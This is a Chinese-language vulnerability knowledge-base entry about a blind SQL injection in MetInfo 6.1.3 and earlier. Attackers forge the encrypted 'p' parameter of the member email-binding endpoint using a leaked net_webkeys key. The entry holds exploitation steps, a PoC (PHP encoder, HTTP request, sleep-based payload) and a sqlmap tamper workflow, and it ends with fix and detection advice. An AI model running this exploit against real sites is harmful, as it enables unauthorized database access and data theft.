---
id: web-generic-sqli-metinfo-member-emailadd-authcode-p-time-blind
title: MetInfo <=6.1.3 前台 SQL 注入：会员接口 member/basic.php?a=dosafety_emailadd 的 p 参数经 authcode 解密后拼入 get_user_by_emailid 邮箱查询，借 config_safe.php 泄露的 net_webkeys 自加密 payload 做时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: metinfo-member-emailadd-authcode-p-time-blind-sqli
tags:
- php
- cms
- metinfo
- sqli
- authcode
- encrypted-param
- time-based
- blind
- member
- front-end
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
affected_versions: MetInfo <= 6.1.3
verification:
  verified_by: V1344
  verified_at: '2026-12-17T03:48:54+08:00'
  notes: 已对照原文全文与31张截图逐项核对：member/basic.php 入口、dosafety_emailadd/get_user_by_email/get_user_by_emailid 代码与行号、authcode 加解密、SQL 拼接与 time-based payload、PHP-TS 下 config_safe.php 泄露 net_webkeys 前提、daddslashes 修复与 sqlmap tamper 流程均与原文一致；原文标题与首行明确标注 metinfo<=6.1.3，affected_versions 保留；未复跑 PoC。
url: /docs/web/generic/sqli/web-generic-sqli-metinfo-member-emailadd-authcode-p-time-blind/
draft: false
kb_aliases:
- MetInfo 6.1.3 前台 SQL 注入
- MetInfo 会员邮箱绑定 SQL 注入
- dosafety_emailadd p 参数注入
- member/basic.php SQL 注入
- get_user_by_emailid 邮箱注入
- authcode 加密参数 SQL 注入
- net_webkeys 密钥泄露利用
---

## 一句话结论

MetInfo <= 6.1.3 的会员接口 `/member/basic.php?a=dosafety_emailadd`（邮箱绑定）把 `p` 参数先交给 `auth->decode()`（Discuz 风格 authcode，密钥取自配置项 `net_webkeys`）解密，再把明文当 `$email` 传入 `editor_uesr_email → get_user_by_email → get_user_by_emailid`，后者直接拼进 `SELECT * FROM met_user WHERE email='{$email}' AND lang='{$M['lang']}'`。拿到 `net_webkeys`（PHP-TS 构建下直接请求 `/config/config_safe.php` 可见源码中的 key）后，用同一 authcode 算法自行加密注入 payload 作为 `p` 发送（需会员 Cookie），即可做时间盲注。

## 原理

- **入口路由**：`/member/basic.php` 把 `$_GET['a']` 赋给 `M_ACTION` 并 `require_once '../app/system/entrance.php'`（内置 MVC 框架在 `/app/system`）；`a=dosafety_emailadd` 路由到 `/app/system/user/web/profile.class.php` 的 `dosafety_emailadd()`。
- **先解密后拼接**：`dosafety_emailadd()` 用 `Load::sys_class('auth', 'new')` 实例化 `auth`，执行 `$email = $auth->decode($_M['form']['p'])`；`$email` 非空时调用 `$this->userclass->editor_uesr_email($_M['user']['id'], $email)`，其内部走 `get_user_by_email($email)`。`get_user_by_email()` 判断 `doemail` 插件：未装插件时 `$emailres = NULL`，满足 `$emailres || $emailres === NULL` 后调用 `get_user_by_emailid($email)`。
- **注入点**：`get_user_by_emailid()` 中 `$query = "SELECT * FROM {$M['table']['user']} WHERE email='{$email}' AND lang='{$M['lang']}'"; $user = DB::get_one($query);`——`$email` 未经任何转义直接拼入单引号内，闭合即可注入。解密后的明文在业务层才出现，请求层的全局过滤（针对密文）拦不到。
- **authcode 与 key**：`auth::__construct()` 取 `$this->auth_key = $_M['config']['net_webkeys']`；`decode($str, $key='')` 调 `authcode($str, 'DECODE', $this->auth_key.$key)`。authcode 是 Discuz 风格：`$key = md5($key)`，由 keya/keyb 与 4 字节 keyc 派生 XOR 密钥流，`base64_decode(substr($string, 4))` 解密，校验 10 位过期时间与 16 位 md5 签名后返回 `substr($result, 26)`。只要掌握 `net_webkeys`，就能用同一类 `encode` 为任意明文生成合法密文。
- **key 泄露**：`/config/config_safe.php` 内容为一行 `<?php/*<net_webkeys>*/?>`。作者实测在 phpstudy 的 PHP-TS（线程安全，Apache 模块）构建下直接 `view-source:` 该文件会返回原始文本（可见 `<?php/*...*/?>` 里的 key）；同版本 PHP-NTS 构建只输出 Warning、不泄露。原文据此判断该利用只适用于 TS 环境；机制原文未进一步确认，按环境差异对待。
- **注入形态与盲注**：payload 例 `aaa@aa.com' or username='tete' and if(length(user())=14,sleep(5),0);#`，拼出的 SQL 为 `SELECT * FROM met_user WHERE email='aaa@aa.com' or username='tete' and if(length(user())=14,sleep(5),0);#' AND lang='cn'`。`#` 把尾巴注释掉；AND 优先级高于 OR，`username='tete'` 填攻击者自己注册的会员用户名以命中有该用户名的行，使 `if(...sleep...)` 被求值。接口只回显“绑定成功/失败”，所以走时间盲注（sleep 5 秒以上才返回）。
- **为什么需要会员权限**：`dosafety_emailadd` 属于 user 模块，用到 `$_M['user']['id']`，必须携带会员登录后的 Cookie；会员可自行注册，权限门槛低。

## 触发条件

- 目标为 MetInfo <= 6.1.3（原文标题与正文明确标注）。
- 能取得 `net_webkeys`：典型是 PHP-TS 构建下 `/config/config_safe.php` 源码直出（返回 `<?php/*<key>*/?>`）；拿不到 key 无法伪造 `p`（NTS 下只输出 Warning）。
- 注册并登录普通会员账号，拿到会员 Cookie。
- 未安装 `doemail` 插件（`get_user_by_email()` 才会走到 `get_user_by_emailid()`）。
- 已知一个会员用户名（可用自己注册的账号）用于 OR 分支命中行。

## 利用步骤

1. 注册会员并登录，取得会员 Cookie。
2. 对 `http://<target>/config/config_safe.php` 发请求或 `view-source:`；若返回 `<?php/*<key>*/?>` 即 PHP-TS 泄露环境，`/*...*/` 内字符串就是 `net_webkeys`。
3. 把 MetInfo 的 `auth` 类复制到本地 PHP（或按原文章中的 authcode 实现）：`$this->auth_key` 换成上一步取得的 key，并把 authcode 里的 `$key = md5($key);` 保持为单 key 派生（原文作者在其本地副本中把第 31 行改为 `$key = md5($key);`）。
4. 本地 `encode` 并 urlencode payload：`aaa@aa.com' or username='<自己注册的会员用户名>' and if(length(user())=14,sleep(5),0);#`。
5. 请求 `GET /member/basic.php?a=dosafety_emailadd&p=<urlencode 密文>` 并带上会员 Cookie；响应耗时约 5 秒即注入成功，替换 if 条件逐位盲注。
6. 批量利用：sqlmap 配自定义 tamper —— tamper 先 GET 目标 `/config/config_safe.php` 去掉 `<?php/*` 与 `*/?>` 取 key，把 `"a.com' or username='test'" + payload` 交给本地 PHP 编码接口（`?key=<net_webkeys>&encodestr=...`，内部 `urldecode` 后 `auth->encode`）返回密文，再让 sqlmap 走 `--technique T`。

## PoC

```php
// net_webkeys 取自 PHP-TS 下可直接读取的 /config/config_safe.php：<?php/*<key>*/?>
$auth = new auth(/* net_webkeys */);
$payload = "aaa@aa.com' or username='tete' and if(length(user())=14,sleep(5),0);#";
$p = urlencode($auth->encode($payload));
```

```http
GET /member/basic.php?a=dosafety_emailadd&p=<urlencode 后的 authcode 密文> HTTP/1.1
Host: <target>
Cookie: <会员登录 Cookie>
```

```sql
-- p 解密为上述 payload 后实际执行的查询
SELECT * FROM met_user WHERE email='aaa@aa.com' or username='tete' and if(length(user())=14,sleep(5),0);#' AND lang='cn'
```

```bash
sqlmap -u "http://<target>/member/basic.php?a=dosafety_emailadd&p=*" \
  --cookie "<会员 Cookie>" --tamper "Metinfo.py" --dbms mysql --technique T
```

说明：`username='tete'` 为攻击者自己注册的会员用户名；`aaa@aa.com'` 闭合 `email='...'` 单引号，`#` 注释掉 `AND lang='cn'`。密文必须用 `net_webkeys` 经同一 authcode 生成（错误 key 解密得空串，接口只提示“验证信息错误或已超时”）。原文在本地完整复现了 sleep 延时，并在公网目标用正确 key 加密的 `p` 得到“绑定成功”响应。

## 变体与关联

- 同 CMS 的 6.2.0 找回密码 `p` 参数注入：[[web-generic-sqli-metinfo-authcode-encrypted-param-unanchored-email]]，同为 authcode 加密参数绕过全局过滤 + `get_user_by_email` 家族 sink，但入口（`getpassword.php` `c=dovalid`）、前置校验绕过（`is_email` 正则缺 `^`）与 sink 函数（`get_user_by_email` 内联拼接 vs 本卡 `get_user_by_emailid`）不同，且本卡需会员登录 + `net_webkeys` 明面泄露。
- 变体：任何 `$auth->decode($_M['form'][...])` 的入口（profile 安全设置、注册、找回密码等）解密后若继续进 SQL 拼接，都可套用“自加密 payload”思路。
- 变体：拿不到 `net_webkeys` 时可换其他泄露途径（源码/备份/`.svn`/文件读取等）。
- 关联：[[web-generic-sqli-aes-cbc-encrypted-param-sqlmap-custom-tamper]]（加密参数 + sqlmap 自定义 tamper 的同类工作流）；[[web-generic-sqli-metinfo-parameter-admin-two-point]]、[[web-generic-sqli-metinfo-search-para-base64-blind]]（同 CMS 其它注入入口）。
- 边界：NTS 或无 key 泄露途径时无法伪造 `p`；安装 `doemail` 插件时不再走 `get_user_by_emailid`；`daddslashes`/参数化修复后失效。

## 检测与防御

- 防御：解密后的数据必须重新校验并使用预处理/转义——原文修复为 `$email = daddslashes($auth->decode($_M['form']['p']));`；`get_user_by_emailid` 改用参数化查询。
- 加固：`/config/config_safe.php` 移出 Web 根或禁止直接访问，确认 PHP 解析正常（PHP-TS 源码直出环境必须修正）；定期轮换 `net_webkeys`；会员接口加频率限制与验证码。
- 检测：`/member/basic.php?a=dosafety_emailadd` 请求携带超长 `p` 且响应耗时呈规律性延迟；对 `/config/config_safe.php` 的 GET 返回 200 且响应体含 `<?php/*` 的访问记录。
